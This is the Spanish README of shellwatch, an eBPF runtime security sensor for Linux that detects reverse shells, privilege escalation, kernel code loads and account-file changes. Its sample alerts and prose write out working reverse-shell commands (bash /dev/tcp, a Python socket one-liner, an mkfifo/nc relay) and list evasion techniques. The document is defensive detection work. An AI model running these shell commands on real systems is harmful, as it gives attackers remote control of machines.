# shellwatch

[English](README.md) | **Español**

Un sensor de seguridad en tiempo de ejecución para Linux construido sobre eBPF. Programas pequeños en el kernel capturan lo que hacen los procesos; un binario estático en Go decide qué significa.

El objetivo es detectar reverse shells y escaladas de privilegios comprobando invariantes del estado del kernel en los puntos que un atacante no puede evitar (exec, fork, un cambio de credenciales, el mapeo de código), en lugar de reconocer secuencias de llamadas al sistema que tienen una docena de formas equivalentes.

> **Estado: inicial (v0.9).** La tubería funciona de punta a punta: la vida de cada proceso, desde que se crea hasta que termina, se captura en el kernel, se entrega en orden, se graba y se reproduce, cada ejecución queda situada en su linaje y en su contenedor, y el lado del kernel se prueba en seis series de kernel. Once detecciones levantan alertas: dos encuentran una shell conectada a la red, cinco los caminos a root que las reglas del sistema no dan, una un programa que corre desde un archivo sin nombre, dos el código que se mete en el kernel en marcha, un módulo o un programa BPF, y una un cambio en los archivos que dicen quién puede iniciar sesión y quién puede volverse root. Se miden contra [un corpus de ataques, un conjunto de escaladas, un conjunto de cargas, un conjunto de ediciones y una suite benigna](#contra-qué-se-probó), con [lo que se les escapa](docs/evasion.md) por escrito. Se instala con un paquete, funciona como servicio sin privilegios y escribe sus alertas en el Elastic Common Schema. Está [comparado con otros sensores](docs/comparison.md). Detecta los exploits públicos de [dos vulnerabilidades reales](docs/cve.md). Lo siguiente son días de uso cotidiano, mira [hacia dónde va](#hacia-dónde-va). Todavía no se debe confiar en nada de esto para proteger una máquina.

![A la izquierda un atacante consigue una shell a través de un servicio web. A la derecha shellwatch lanza en ese momento una alerta crítica, con el origen de la shell.](docs/images/demo.svg)

*Un servicio web con una inyección de órdenes, atacado en una máquina virtual. El texto y los tiempos son [los de la grabación](test/demo/recording.json); `make demo` hace otra.*

## Pruébalo

Compilar solo necesita Go. El objeto del kernel está dentro del repositorio, así que no interviene ningún compilador de C.

El repositorio trae una grabación hecha en una máquina virtual mientras dos shells se conectaban de vuelta a un oyente: la clásica `bash -i >& /dev/tcp/...` y un script de Python que pone un socket en sus propios descriptores y arranca `/bin/sh`. Reproducirla no necesita privilegios y da las alertas que dio el sensor en vivo:

```console
$ make build
$ bin/shellwatch replay test/replays/direct-shell.jsonl
10:10:24.114277 alert incident=1 change=opened severity=critical rule=R1 name=direct-shell pid=74 ppid=73 uid=0 euid=0 comm="bash" file="/usr/bin/bash" args=["bash" "-i"] stdio=[tcp:127.0.0.1:50374->127.0.0.1:4444 tcp:127.0.0.1:50374->127.0.0.1:4444 tcp:127.0.0.1:50374->127.0.0.1:4444] peer=127.0.0.1:4444 lineage=["init" "shell.sh" "bash" "bash"] why=["standard input and output are a TCP socket connected to 127.0.0.1 port 4444" "the program is named like a shell or a script interpreter: bash"]
10:10:24.552920 alert incident=2 change=opened severity=critical rule=R1 name=direct-shell pid=79 ppid=78 uid=0 euid=0 comm="python3" file="/usr/bin/python3" args=["/usr/bin/python3" "-c" "import os, socket, subprocess\ns = socket.socket()\ns.connect((\"127.0.0.1\", 4444))\nfor fd in (0, 1, 2):\n    os.dup2(s.fileno(), fd)\nsubprocess.call([\"/bin/sh\", \"-i\"])"] stdio=[tcp:127.0.0.1:50386->127.0.0.1:4444 tcp:127.0.0.1:50386->127.0.0.1:4444 tcp:127.0.0.1:50386->127.0.0.1:4444] peer=127.0.0.1:4444 lineage=["init" "shell.sh" "python3" "python3"] why=["standard input and output are a TCP socket connected to 127.0.0.1 port 4444" "the program is named like a shell or a script interpreter: python3"]
```

Una alerta es una línea. `incident` numera la intrusión a la que pertenece y `change` dice si esta línea la abre o la agrava. Cada una de esas shells ejecutó después varias órdenes, y todas heredaron la conexión: se cuentan dentro del incidente, no se imprimen como alertas propias. `severity` sigue para qué puede servir la conexión: entrada y salida en la red es `high`, y un programa con nombre de shell sube un escalón. `why` dice qué se vio, con palabras. La segunda alerta se levanta cuando el proceso de Python crea un hijo, antes de que se ejecute ninguna shell: lo que se comprueba es qué son los descriptores, no qué llamadas los pusieron ahí ni cómo se llama el programa. [ADR 0007](docs/adr/0007-direct-shell-is-a-state-of-the-standard-descriptors.md), [ADR 0008](docs/adr/0008-one-alert-per-incident.md)

Una segunda grabación se hizo mientras una shell leía de una tubería con nombre y `nc` llevaba lo que leía y lo que escribía, la línea clásica `cat f | sh -i 2>&1 | nc host port > f`. Esa shell no tiene ningún socket:

```console
$ bin/shellwatch replay test/replays/relayed-shell.jsonl
13:21:43.875392 alert incident=1 change=opened severity=high rule=R2 name=relayed-shell pid=81 ppid=77 uid=0 euid=0 comm="sh" file="/usr/bin/sh" image="bash" args=["sh" "-i"] stdio=[pipe pipe pipe] peer=127.0.0.1:4444 relays=[pid=82 comm="nc" exe="/usr/bin/nc" for=input,output input_via=80 holds=tcp:127.0.0.1:39454->127.0.0.1:4444] lineage=["init" "session.sh" "relay.sh" "sh"] why=["standard input is a pipe and standard output is a pipe" "one process holds the other end of both, and a TCP socket connected to 127.0.0.1 port 4444" "the program is named like a shell or a script interpreter and was started to read what it runs from standard input: bash"]
```

Sus tres descriptores son tuberías. `image` es el nombre del archivo que se ejecuta, y se muestra cuando la ruta no termina en él: en la máquina de la grabación `/usr/bin/sh` es un enlace a bash. `relays` nombra el proceso al que llevan las dos: `nc`, que tiene la conexión, lee lo que la shell imprime y la alimenta a través del `cat` que es el pid 80. El sensor lo supo preguntándole al kernel quién tenía las dos tuberías. La primera vez que preguntó, cuando arrancó la shell, `nc` todavía no se había conectado; volvió a preguntar 300 ms después, y esa es la hora de la alerta. Las respuestas del kernel son eventos de la grabación, `-show holdings` las imprime, y por eso una reproducción llega a la misma alerta sin un kernel al que preguntar. [ADR 0010](docs/adr/0010-the-other-end-of-a-file-is-asked-for.md), [ADR 0011](docs/adr/0011-a-relayed-shell-is-a-shell-whose-two-sides-lead-to-a-connection.md)

Algunos programas están en uno de esos estados a propósito: un servicio que inetd o systemd arranca sobre la conexión aceptada la tiene como entrada estándar, y a la shell de un inicio de sesión por ssh la maneja sshd desde una conexión. Una excepción se lo dice al sensor. Nombra el programa por la identidad de su ejecutable, dispositivo e inodo, y por dónde corre, nunca por su nombre, y tiene que dar un motivo. [docs/exceptions.md](docs/exceptions.md)

```console
$ sudo bin/shellwatch run -exceptions /etc/shellwatch/exceptions.yaml
```

El sensor también puede rechazar esa primera shell en vez de solo informar de ella. `-block` está apagado mientras no se pida y necesita el módulo de seguridad de BPF, que `doctor` busca. Aquí se tecleó `bash -i >& /dev/tcp/127.0.0.1/4444 0>&1` en una máquina virtual con kernel 6.12:

```console
$ sudo bin/shellwatch run -block
17:57:22.815295 alert incident=1 change=opened severity=critical rule=R1 name=direct-shell pid=97 ppid=96 uid=0 euid=0 comm="bash" file="/usr/bin/bash" args=["bash" "-c" "bash -i >& /dev/tcp/127.0.0.1/4444 0>&1"] stdio=[tcp:127.0.0.1:43548->127.0.0.1:4444 tcp:127.0.0.1:43548->127.0.0.1:4444 tcp:127.0.0.1:43548->127.0.0.1:4444] peer=127.0.0.1:4444 refused="/usr/bin/bash" because=file lineage=["init" "sh" "bash" "bash"] why=["standard input and output are a TCP socket connected to 127.0.0.1 port 4444" "the program it asked to run is named like a shell or a script interpreter: bash" "the execution was refused"]
```

El proceso de la alerta es el que pidió, y `refused` es el archivo que no se le dejó ejecutar. El bash interactivo nunca arrancó: quien lo pidió recibió "Operation not permitted" y siguió. No se mata nada, y no se rechaza nada que la alerta no hubiera considerado crítico. [docs/detections/R1-direct-shell.md](docs/detections/R1-direct-shell.md#refusing-the-shell)

Para las herramientas que recogen registros, `-output ecs` escribe cada alerta como una línea de JSON con los nombres de campo del Elastic Common Schema: el proceso y su padre, el archivo, los dos extremos de la conexión, la regla y la técnica de MITRE ATT&CK. `-output ocsf` escribe lo mismo como un Detection Finding del Open Cybersecurity Schema Framework, y las pruebas comprueban lo que escribe contra el esquema. [docs/alerts.md](docs/alerts.md)

En vivo, el sensor calla hasta que algo va mal. `-show` añade los eventos con los que trabaja:

```console
$ sudo bin/shellwatch run -show exec
09:48:01.912648 exec pid=74 ppid=73 uid=0 euid=0 comm="sh" file="/bin/sh" args=["sh" "-c" "ls / >/dev/null; uname -r"] stdio=[pts/0 pts/0 pts/0] lineage=["init" "demo.sh" "script" "sh"]
09:48:01.919406 exec pid=75 ppid=74 uid=0 euid=0 comm="ls" file="/usr/bin/ls" args=["ls" "/"] stdio=[pts/0 null pts/0] lineage=["init" "demo.sh" "script" "sh" "ls"]
09:48:01.924471 exec pid=74 ppid=73 uid=0 euid=0 comm="uname" file="/usr/bin/uname" args=["uname" "-r"] stdio=[pts/0 pts/0 pts/0] lineage=["init" "demo.sh" "script" "uname"]
```

`lineage` es de dónde viene el proceso, con el ancestro más antiguo primero. Llega hacia atrás a través de procesos que ya estaban corriendo cuando arrancó el sensor y de ancestros que ya terminaron. Un proceso dentro de un contenedor lleva además `container=` con el id corto del contenedor, y en un nodo de Kubernetes el espacio de nombres, el pod y el nombre que el pod le da al contenedor. Una cadena a la que le falta un ancestro empieza con `...` en lugar de parecer completa.

`stdio` es lo que eran los descriptores 0, 1 y 2 del proceso en ese instante: una terminal (`pts/0`), `null`, un archivo (`file`), una tubería (`pipe`), un socket local (`unix`), una conexión de red con sus dos extremos (`tcp:LOCAL->REMOTO`), o `-` si está cerrado. Los nombres se arman con números que el kernel reportó sobre el archivo abierto (su tipo, su dispositivo, su sistema de archivos, la familia y las direcciones de un socket), nunca con una ruta ni con el nombre del programa.

Toda cadena que viene del sistema vigilado se pone entre comillas y se escapa antes de llegar a la terminal: un nombre de archivo, un argumento o el nombre de un ancestro no puede repintar la pantalla ni falsificar una línea.

El sensor reporta la vida completa de un proceso. Aquí un shell crea un proceso que ejecuta un programa con una conexión TCP como entrada, salida y error estándar, y que luego ejecuta otro. La alerta llega justo después del evento que la explica, y la segunda ejecución entra en el incidente sin una línea propia:

```console
$ sudo bin/shellwatch run -show fork,exec,exit
09:48:01.949489 fork pid=78 ppid=77 uid=0 euid=0 comm="bash" stdio=[pts/0 pts/0 pts/0]
09:48:01.950733 exec pid=78 ppid=77 uid=0 euid=0 comm="env" file="/usr/bin/env" args=["env" "true"] stdio=[tcp:127.0.0.1:59162->127.0.0.1:4444 tcp:127.0.0.1:59162->127.0.0.1:4444 tcp:127.0.0.1:59162->127.0.0.1:4444] lineage=["init" "demo.sh" "script" "bash" "env"]
09:48:01.950733 alert incident=1 change=opened severity=high rule=R1 name=direct-shell pid=78 ppid=77 uid=0 euid=0 comm="env" file="/usr/bin/env" args=["env" "true"] stdio=[tcp:127.0.0.1:59162->127.0.0.1:4444 tcp:127.0.0.1:59162->127.0.0.1:4444 tcp:127.0.0.1:59162->127.0.0.1:4444] peer=127.0.0.1:4444 lineage=["init" "demo.sh" "script" "bash" "env"] why=["standard input and output are a TCP socket connected to 127.0.0.1 port 4444"]
09:48:01.952874 exec pid=78 ppid=77 uid=0 euid=0 comm="true" file="/usr/bin/true" args=["true"] stdio=[tcp:127.0.0.1:59162->127.0.0.1:4444 tcp:127.0.0.1:59162->127.0.0.1:4444 tcp:127.0.0.1:59162->127.0.0.1:4444] lineage=["init" "demo.sh" "script" "bash" "true"]
09:48:01.953782 exit pid=78 status=0
```

| Evento | Cuándo | Qué lleva |
| --- | --- | --- |
| `exec` | Un proceso reemplaza su imagen | Quién es y quién lo creó, su uid real y efectivo, el archivo que se ejecuta (dispositivo e inodo, dueño y modo, y el nombre que tiene en su directorio), la ruta que se le pasó a `execve`, los argumentos, su grupo de control, sus espacios de nombres de montaje y de pid, y qué son sus descriptores 0, 1 y 2: el tipo de archivo y su identidad y, si es un socket, su familia, protocolo, estado y sus dos extremos |
| `fork` | Se crea un proceso. Los hilos no son procesos y no se reportan | Los mismos datos sobre el proceso nuevo, salvo la ruta y los argumentos |
| `exit` | Termina el último hilo de un proceso | Su código de salida, o la señal que lo mató |
| `snapshot` | Una vez por cada proceso que ya estaba corriendo cuando arrancó el sensor | Los mismos datos que `fork`, más la ruta de su imagen y sus argumentos |
| `holdings` | El sensor le preguntó al kernel quién tiene un archivo, o qué tiene un proceso, y esta es la respuesta | Los archivos abiertos por los que se preguntó: el proceso, el número de descriptor, qué es el archivo, y la identidad de su otro extremo cuando es un socket local o el lado maestro de un pseudoterminal |
| `creds` | Un proceso está a punto de recibir credenciales que tienen más que las suyas: un id de usuario que pasa a 0, una capacidad que no tenía permitida, un espacio de nombres de usuario menos profundo que el suyo. También cuando se le encuentran otras que las últimas que recibió | Los mismos datos que `fork`, los dos juegos de credenciales (ids de usuario y de grupo, capacidades, espacio de nombres de usuario) y, cuando las da la ejecución de un programa, el archivo del que vienen, con su ruta y quién lo controla a él y a su directorio |
| `code` | Un proceso que tiene privilegios porque se los dio un programa va a ejecutar código de un archivo que no es de root, o que alguien más puede escribir. Una vez por proceso y archivo | Los mismos datos que `fork`, el archivo con su dueño, su grupo, su modo y su ruta, y el programa que dio los privilegios |
| `helpers` | Una vez, cuando arranca el sensor | Las rutas de los programas que el kernel tiene configurados para arrancar por su cuenta, como `modprobe` y el que recibe los fallos |
| `cgroup`, `cgroup_gone` | Se crea o se elimina un grupo de control, y una vez por cada grupo que ya existía | Su id y su ruta, que es lo que une un proceso con su contenedor |
| `refused` | Solo con `run -block`: el kernel no dejó que un proceso ejecutara un archivo, porque habría sido una shell cuya entrada y salida estándar son una conexión | Los mismos datos que `fork` sobre el proceso que lo pidió, el archivo que pidió (dispositivo e inodo, dueño, grupo, modo y tamaño, y el nombre que tiene en su directorio), la ruta que dio, y cuál de las dos razones fue |
| `pod` | En un nodo de Kubernetes, antes del primer evento de un proceso que está en un pod, y otra vez cuando se conoce el nombre de su contenedor | El grupo de control, el uid del pod y lo que el sensor leyó de los archivos del nodo: su espacio de nombres, su nombre y el nombre del contenedor |
| `loss` | El kernel tuvo que descartar registros porque el ring buffer estaba lleno | Cuántos, por tipo de evento |

Los ganchos se conectan antes de tomar la instantánea, así que un proceso que nace en medio se ve dos veces en lugar de ninguna.

Graba lo que reporta el kernel y reprodúcelo después, en cualquier máquina y sin privilegios:

```console
$ sudo bin/shellwatch record -o events.jsonl
$ bin/shellwatch replay events.jsonl
$ bin/shellwatch replay -output jsonl events.jsonl
```

Una grabación es JSON Lines con versión de formato, escrita solo en ASCII imprimible, de modo que un nombre de archivo hostil no puede colar en ella una secuencia de escape de terminal ni un carácter que reordene el texto. El lector acepta una línea solo en la forma exacta en que el escritor la produce, y así no queda espacio para que dos herramientas lean la misma línea de forma distinta. `record` nunca escribe a través de una ruta que ya existe. La reproducción pasa por el mismo código que los eventos en vivo, y eso permite probar en CI toda la lógica que está por encima del kernel sin kernel y sin root. Cuando el kernel tuvo que descartar eventos porque el ring buffer estaba lleno, `run` y `record` lo dicen y un evento `loss` marca el lugar en el flujo: una salida con huecos no debe parecer completa.

Para dejarlo funcionando, instala el paquete Debian o RPM de una versión: trae un [servicio de systemd](docs/service.md), y sus archivos van firmados y [se pueden verificar](docs/service.md). `shellwatch baseline` propone las [excepciones](docs/exceptions.md#starting-from-a-recording) de la máquina a partir de una grabación, para que las revises, y hay un [panel de ejemplo](examples/dashboard/README.md) para las alertas.

El servicio nunca se ejecuta como root. Arranca con cuatro capacidades y renuncia a ellas en cuanto está vigilando, así que quien lee los nombres y argumentos de un atacante es un proceso sin privilegios, sin red y sin ningún archivo donde escribir. [ADR 0019](docs/adr/0019-the-sensor-gives-up-its-privileges-once-it-watches.md)

En Kubernetes corre como un [DaemonSet](docs/kubernetes.md), desde una imagen que trae el programa y nada más, y una alerta dice el espacio de nombres, el pod y el contenedor. El pod no es privilegiado. No tiene token para el servidor de la API ni el socket del motor de contenedores: los nombres salen de archivos del nodo. Arranca como root con cinco capacidades, porque Kubernetes no se las da a nadie más, y pasa a ser un usuario propio sin ninguna en cuanto está vigilando. [ADR 0025](docs/adr/0025-a-pod-is-named-from-the-files-of-its-node.md)

Requisitos para ejecutar: Linux en x86-64 con kernel 5.15 o superior, o en arm64 con kernel 6.4 o superior, con BTF (existe `/sys/kernel/btf/vmlinux`), y `CAP_BPF` más `CAP_PERFMON`, o root. `doctor` los comprueba, y con privilegios además carga los programas, sin engancharlos, para demostrar que el verificador de este kernel los acepta:

```console
$ sudo bin/shellwatch doctor
[ok]   Architecture              x86-64
[ok]   Kernel release            "6.12.123" is 5.15 or newer
[ok]   Kernel BTF                /sys/kernel/btf/vmlinux exists
[ok]   Capabilities              CAP_SYS_ADMIN is effective
...
[ok]   Sensor programs           the kernel verifier accepts them
[ok]   Blocking                  possible: the BPF security module is active and the kernel accepts the programs that refuse an execution

The sensor can run here.
```

Termina con estado 1 y nombra la comprobación fallida cuando el sensor no puede correr, de modo que un despliegue pueda negarse a arrancar a ciegas en lugar de descubrirlo después.

## Cómo está construido

- **Hechos en el kernel, decisiones en espacio de usuario.** Los programas eBPF leen el estado del kernel en el instante en que algo ocurre, cuando el proceso no tiene ventana para cambiarlo, y lo envían. Qué es legítimo, qué es una excepción y cómo se correlacionan las cosas se decide en Go, donde se puede probar y cambiar sin pelear con el verificador. [ADR 0003](docs/adr/0003-kernel-user-boundary.md)
- **Invariantes en puntos de paso obligado, no secuencias de syscalls.** Ningún programa se engancha a un tracepoint de llamada al sistema. Esos no ven las llamadas de 32 bits en x86-64 ni las operaciones hechas por io_uring, y toda secuencia tiene equivalentes. [ADR 0002](docs/adr/0002-invariants-not-sequences.md)
- **Identidades que no se pueden reutilizar ni renombrar.** Un proceso es su pid más su tiempo de arranque: el kernel reutiliza los pid, y el par es único mientras la máquina esté encendida. Un archivo es su dispositivo más su inodo: lo que se ejecuta se identifica por lo que el kernel abrió, no por una ruta que un instante después puede apuntar a otro sitio.
- **Una tabla de procesos construida solo con los eventos.** El linaje y el contenedor salen de una tabla que nunca mira la máquina: recibe los mismos eventos que se graban, así que una grabación reproduce las mismas respuestas. Guarda un número acotado de procesos, recuerda uno que terminó solo mientras algo que sigue en la tabla desciende de él, y cuenta con que habrá huecos: cuando un pid vuelve con otro tiempo de arranque, se deduce la salida que no se vio.
- **Detecciones que leen estado, no nombres.** La primera pregunta qué son los descriptores 0, 1 y 2. Un socket de internet que no está en escucha es una señal con cualquier nombre de programa; el nombre solo la hace más urgente. [ADR 0007](docs/adr/0007-direct-shell-is-a-state-of-the-standard-descriptors.md)
- **El otro extremo se pregunta, no se sigue.** La segunda detección necesita saber quién tiene el otro extremo de una tubería o de una terminal. Ningún gancho sigue a `pipe`, `dup` o `socketpair`: cuando hay una pregunta, un iterador de BPF recorre una vez las tablas de archivos abiertos, y la respuesta viaja como un evento, así que queda grabada y una reproducción no pregunta nada. [ADR 0010](docs/adr/0010-the-other-end-of-a-file-is-asked-for.md), [ADR 0011](docs/adr/0011-a-relayed-shell-is-a-shell-whose-two-sides-lead-to-a-connection.md)
- **Un privilegio se juzga por las credenciales de las que viene.** La tercera detección no tiene una lista de programas que pueden llegar a root. Lee las credenciales anteriores y las nuevas en la función donde el kernel las instala, y le aplica al par las reglas del propio kernel: `sudo` pasa porque su transición está permitida, no por su nombre. La cuarta recuerda lo que se instaló, y encuentra lo que se escribió encima. Las otras tres preguntan quién controla el código que corre como root: el que carga un programa set-user-ID, ese mismo programa, y el que el kernel arranca por su cuenta. [ADR 0012](docs/adr/0012-a-privilege-is-judged-by-the-credentials-it-came-from.md), [ADR 0013](docs/adr/0013-credentials-are-compared-with-the-last-ones-installed.md), [ADR 0015](docs/adr/0015-code-with-given-privileges-must-be-of-root.md), [ADR 0016](docs/adr/0016-a-program-that-gives-root-must-be-under-the-control-of-root.md), [ADR 0017](docs/adr/0017-the-kernel-may-only-start-what-it-was-set-up-to.md)
- **Excepciones por identidad.** Lo legítimo se nombra por el dispositivo y el inodo de su ejecutable, que debe ser de root, junto con aquello de lo que desciende o el grupo de control donde corre. Un nombre, una ruta, un enlace o un montaje encima de la ruta ni crean ni burlan una excepción. El archivo se lee de forma estricta y su hash se imprime al arrancar. [ADR 0009](docs/adr/0009-exceptions-by-file-identity.md)
- **Una alerta por incidente.** Lo que arranca un proceso sospechoso pertenece al mismo incidente. Se levanta una alerta cuando un incidente se abre y de nuevo solo cuando se agrava, sin ningún reloj de por medio, así que una grabación se reproduce con las mismas alertas. Una rutina que repite la misma alerta se [cuenta a partir de la tercera](docs/alerts.md#the-same-alert-again), salvo que sea urgente. [ADR 0008](docs/adr/0008-one-alert-per-incident.md)
- **Un solo anillo ordenado.** Los eventos viajan por un ring buffer de BPF compartido por todas las CPU, que conserva un único orden global, y las pérdidas se cuentan por tipo de evento.
- **Un objeto del kernel reproducible.** El objeto embebido en el binario lo construye un compilador fijado a partir de cabeceras fijadas, y CI lo reconstruye y falla ante cualquier diferencia. [ADR 0005](docs/adr/0005-reproducible-kernel-object.md), [ADR 0006](docs/adr/0006-kernel-types-from-the-test-matrix.md)

Todas las decisiones están en [docs/adr](docs/adr/README.md).

## Kernels probados

Los programas del kernel se cargan y se ejercitan dentro de máquinas virtuales, en cada pull request, en estos kernels:

| Serie | Versión probada el 23 dic 2026 |
| --- | --- |
| 5.15 | 5.15.221 |
| 6.1 | 6.1.196 |
| 6.6 | 6.6.166 |
| 6.12 | 6.12.123 |
| 6.18 | 6.18.70 |
| 7.3 | 7.3.10 |

Son los kernels estables de kernel.org que publica [cilium/ci-kernels](https://github.com/cilium/ci-kernels), más el kernel del propio runner de CI. Solo se declara soportado lo que esta matriz prueba; los kernels de distribución, con sus propios parches, todavía no están en ella. [ADR 0001](docs/adr/0001-supported-kernels.md)

### arm64

En arm64 el sensor necesita Linux 6.4 o superior, compilado con `CONFIG_DYNAMIC_FTRACE_WITH_DIRECT_CALLS`: los kernels de arm64 más viejos no pueden enganchar un programa a una función del kernel, que es lo que son 31 de sus 49 programas. Por debajo de eso `doctor` y `run` lo dicen y no cargan nada. Los programas del kernel son las mismas fuentes, compiladas una segunda vez contra los tipos de un kernel de arm64. [ADR 0029](docs/adr/0029-arm64-from-the-first-kernel-that-attaches-to-a-function.md)

Las máquinas virtuales de la matriz de arriba son de x86-64. Los runners de arm64 de GitHub no tienen KVM, así que en arm64 cada pull request prueba el kernel del runner, y dos kernels más viejos emulados en un runner de x86-64 con una parte de las pruebas. Esto es lo que se midió antes de que corriera el primero de esos trabajos, el 27 dic 2026, en una máquina x86-64 que emulaba el kernel con QEMU y sin KVM:

| Qué | Dónde | Resultado |
| --- | --- | --- |
| El sensor se niega a arrancar, y el kernel rechaza el enganche por sí mismo | arm64 6.1, emulado | 1 prueba, pasó, en 12 s |
| Las pruebas de lo que se captura, de los descriptores de un proceso y de una shell retransmitida | arm64 6.6, emulado | 31 de 31 pasaron, en unos 5 minutos |
| Las pruebas de contenedores sobre overlay, de los ayudantes del kernel, de un sensor sin sus privilegios y de las dos copias de un gancho | arm64 6.6, emulado | 7 pasaron, 2 fallaron |
| Todas las pruebas del kernel | arm64 6.12, emulado | 85 pasaron, 10 no corrieron por faltarles lo que necesitan, 12 fallaron, y la corrida se cortó a los 24 minutos con unas 45 pruebas sin empezar |
| Las mismas pruebas tras el cambio, en x86-64 | x86-64 6.12, con KVM | 156 pasaron, 3 no corrieron |

Las 12 que fallaron, y una de las dos en 6.6, fallaron por una razón que no es arm64: los archivos de un invitado emulado son del usuario que lo arrancó y no de root, y las pruebas de excepciones y de programas set-user-ID toman eso, con razón, por un sistema que controla otro. La otra en 6.6, una prueba de muchos procesos a la vez, se quedó sin tiempo bajo emulación. Ninguna está entre las pruebas que corren los trabajos emulados.

Compilado para arm64 y todavía sin correr en ningún sitio: el programa de una versión, su archivo, sus paquetes Debian y RPM y su imagen de contenedor. Sin compilar para arm64: el módulo de kernel del laboratorio, así que las escaladas y las pruebas que cargan un módulo nunca corrieron allí. Sin probar: el corpus de ataques, el servicio bajo systemd, Kubernetes y la comparación con otras herramientas, de los que los dos primeros tienen un trabajo en el runner de arm64.

## Contra qué se probó

Las detecciones se corren contra un [corpus de ataques](docs/corpus.md): 58 formas de conseguir una shell por la red, una por script, tomadas de revshells.com, de GTFOBins y de las formas conocidas de esquivar un sensor como este. El laboratorio hace de otro extremo de cada shell y le hace una pregunta, así que una técnica que en realidad no funciona hace fallar la corrida en vez de contar como detectada.

| | Técnicas | Qué dice el sensor |
| --- | --- | --- |
| Una shell o un intérprete con la conexión en sus descriptores: bash, zsh, python, perl, ruby, node, php, socat, busybox, C compilado; reversos y de escucha; TCP, UDP, IPv6 y MPTCP | 32 | alerta, por la primera detección |
| Lo mismo, hecho difícil de ver: renombrado, alcanzado por un enlace con otro nombre, ejecutado desde memoria, ejecutado desde un archivo que fue borrado, ejecutado a través de `ld.so`, vuelto a ejecutar como `/proc/self/exe`, con el nombre falseado, con llamadas al sistema de 32 bits, con el descriptor pasado desde otro proceso, con un socket en escucha que se conecta después | 10 | alerta, por la primera detección |
| Una shell retransmitida: tuberías, un pseudoterminal o un socket local, con otro proceso llevando los bytes: `mkfifo` con `nc` o `telnet`, `ncat -e`, `socat`, node, un pseudoterminal desde Python, una shell alcanzada por un enlace con otro nombre o copiada con otro; TCP y UDP | 10 | alerta, por la segunda detección |
| Una shell retransmitida escrita para esquivar la segunda detección: una shell a la que se le da un bucle con `-c`, dos retransmisores en fila | 2 | **nada**, cada una es un límite conocido |
| Un implante que no usa shell | 2 | **nada**, fuera de alcance |
| Un implante que no usa shell, ejecutado desde un archivo en memoria que no tiene nombre | 1 | alerta, por la octava detección |
| Una shell a la que solo se le dan órdenes internas | 1 | **nada** hasta su primer programa |

Las 58 dan el veredicto esperado en cada kernel de la matriz; `make lab` las corre, y también [un flujo de trabajo](.github/workflows/lab.yml), en máquinas virtuales, en el runner y con los ataques dentro de un contenedor. Qué se le escapa al sensor, y por qué, está en [docs/evasion.md](docs/evasion.md).

Los privilegios se prueban aparte, con [dieciséis escaladas](docs/escalations.md), cada una de un usuario corriente que tiene que acabar leyendo un archivo de root. El último paso de un exploit del kernel, que es hacer que entregue las credenciales de root, lo da un módulo de kernel pequeño. Un programa set-user-ID con un fallo a propósito representa los que tuvieron programas reales. Todo se instala solo en las máquinas virtuales del laboratorio:

| | Escaladas | Qué dice el sensor |
| --- | --- | --- |
| El kernel instala credenciales nuevas: todas las de init, solo el id efectivo, solo las capacidades, y desde dentro de un espacio de nombres de usuario | 4 | alerta, `critical`, por la tercera detección |
| No se instala nada: los ids se escriben encima de las credenciales en uso, o se hace que el proceso apunte a las de root, del todo o solo para lo que hace | 4 | alerta, `critical`, por la cuarta detección |
| Un programa set-user-ID carga una biblioteca, o ejecuta un programa o un script, que escribió su usuario | 3 | alerta, `critical`, por la quinta detección |
| Un programa que da root está en un directorio del usuario, o es del usuario | 2 | alerta, `high` y `critical`, por la sexta detección |
| Se escribe encima de la ruta de un programa que el kernel arranca por su cuenta: la de `modprobe`, y la del que recibe los fallos | 2 | alerta, `critical`, por la séptima detección |
| Un programa set-user-ID arranca una shell, y la shell lee por su cuenta el script del usuario | 1 | nada: el único programa que corre es uno de root |

El código que se mete en el kernel se prueba con [catorce cargas](docs/loads.md), cada una hecha por root: un módulo, o un programa BPF de dos instrucciones. Entre ellas está lo que un sistema hace por su cuenta, y también lo que se espera que el sensor no vea. El módulo no hace nada, y se carga solo en las máquinas virtuales del laboratorio:

| | Cargas | Qué dice el sensor |
| --- | --- | --- |
| Un módulo desde un directorio temporal, desde un archivo en memoria, desde un archivo que fue borrado, o desde una copia del árbol de módulos bajo un directorio de todos | 4 | alerta, `high`, por la novena detección |
| Un módulo que un intérprete entrega al kernel desde su propia memoria | 1 | alerta, `medium`, por la novena detección |
| Un módulo que no se compiló con el kernel, en un archivo de root donde se guardan los módulos del kernel, como lo deja DKMS | 1 | alerta, `low`, por la novena detección |
| Un programa BPF para las funciones del kernel o para un dispositivo de red, cargado con la llamada al sistema a secas | 2 | alerta, `medium`, por la décima detección |
| Lo mismo, con un cargador que es un archivo de un usuario corriente | 1 | alerta, `high`, por la décima detección |
| Lo que hace un sistema: un módulo que dice ser del kernel, cargado desde donde se guardan, un programa BPF para los dispositivos de un grupo de control, y uno que filtra un socket | 3 | nada, como debe ser |
| Un filtro clásico en un socket que recibe todos los paquetes, como el que usa BPFDoor, y un programa BPF del tipo para un socket puesto en un socket así | 2 | **nada**, cada uno un límite conocido |

Los cambios en los archivos de las cuentas se prueban con [treinta ediciones](docs/accounts.md), cada una hecha por root, en un árbol de directorios que hace de máquina: no se cambia ninguna cuenta de una máquina real. Entre ellas están las herramientas de un sistema, corridas de verdad, y también lo que se espera que el sensor no vea:

| | Ediciones | Lo que dice el sensor |
| --- | --- | --- |
| Una cuenta con id de usuario 0, una contraseña vacía o un miembro nuevo de un grupo, escritos en el archivo donde está, o con `sed -i`, un renombrado, un segundo nombre, un mapeo o `/proc/self/root`; una regla añadida a un archivo de sudo; `doas.conf` convertido en un enlace simbólico | 14 | alerta, `medium`, por la undécima detección |
| Un archivo nuevo con una regla en `sudoers.d`, escrito ahí o movido ahí, y `visudo` | 3 | alerta, `low`, por la undécima detección |
| La misma cuenta, añadida desde una shell sobre una conexión | 1 | alerta, en el incidente de la shell, por la primera y la undécima detección |
| Lo que hace un sistema: `useradd` y `userdel`, `groupadd` y `gpasswd`, `usermod`, `chpasswd`, `chage`, un usuario de sistema de un paquete con `useradd -r` y con `systemd-sysusers`, `vipw`, y un usuario que cambia su propia contraseña con `passwd` | 9 | nada, como debe ser |
| Un segundo root añadido con `useradd -o -u 0`, una llave para root en `authorized_keys`, y una línea en `/etc/pam.d` | 3 | **nada**, cada uno un límite conocido |

